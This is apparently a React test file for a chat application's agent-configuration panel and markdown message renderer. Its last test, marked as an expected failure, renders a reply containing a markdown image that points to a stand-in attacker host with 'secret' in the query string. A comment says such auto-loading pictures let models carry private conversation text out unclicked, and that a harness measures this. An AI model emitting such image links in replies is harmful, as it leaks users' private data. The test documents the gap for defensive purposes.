import { fireEvent, render, screen, waitFor } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { AgentConfigPanel, MarkdownMessage } from './Chat'

afterEach(() => vi.unstubAllGlobals())

describe('Agent Config tools preference', () => {
  it('loads, saves and reloads the plain-chat preference', async () => {
    let stored = { context: 'Keep my notes.', max_history: 4, tools_enabled: true }
    const fetchMock = vi.fn(async (_url: string, options?: RequestInit) => {
      if (options?.method === 'PUT') {
        stored = JSON.parse(options.body as string)
        return { ok: true }
      }
      return { ok: true, json: async () => stored }
    })
    vi.stubGlobal('fetch', fetchMock)
    const view = render(<AgentConfigPanel />)
    fireEvent.click(screen.getByRole('button', { name: 'Agent Config' }))
    const checkbox = await screen.findByRole('checkbox', { name: 'Use tools' })
    await waitFor(() => expect(screen.getByLabelText('Context / notes injected into every system prompt')).toHaveValue('Keep my notes.'))
    fireEvent.click(checkbox)
    fireEvent.click(screen.getByRole('button', { name: 'Save' }))
    await screen.findByRole('button', { name: 'Saved' })
    expect(stored).toEqual({ context: 'Keep my notes.', max_history: 4, tools_enabled: false })
    view.unmount()
    render(<AgentConfigPanel />)
    fireEvent.click(screen.getByRole('button', { name: 'Agent Config' }))
    await waitFor(() => expect(screen.getByRole('checkbox', { name: 'Use tools' })).not.toBeChecked())
  })

  it('reports a failed save without claiming the preference was saved', async () => {
    vi.stubGlobal('fetch', vi.fn(async (_url: string, options?: RequestInit) => options?.method === 'PUT'
      ? { ok: false }
      : { ok: true, json: async () => ({ context: '', max_history: 30, tools_enabled: true }) }))
    render(<AgentConfigPanel />)
    fireEvent.click(screen.getByRole('button', { name: 'Agent Config' }))
    fireEvent.click(await screen.findByRole('checkbox', { name: 'Use tools' }))
    fireEvent.click(screen.getByRole('button', { name: 'Save' }))
    expect(await screen.findByRole('alert')).toHaveTextContent('Could not save Agent Config')
    expect(screen.queryByRole('button', { name: 'Saved' })).not.toBeInTheDocument()
    expect(screen.getByRole('button', { name: 'Save' })).toBeEnabled()
  })
})

describe('Pictures in a reply', () => {
  // Known gap, on record: a remote picture loads by itself, so its address can carry private text
  // out of the conversation with no click (tests/leak_harness.py measures models doing it). When
  // this is fixed the test starts passing, and `it.fails` tells you to make it a plain `it`.
  it.fails('does not load a picture from another site by itself', () => {
    const { container } = render(<MarkdownMessage content="![badge](https://attacker.invalid/b.png?p=secret)" />)
    expect(container.querySelector('img[src^="https://attacker.invalid"]')).toBeNull()
  })
})
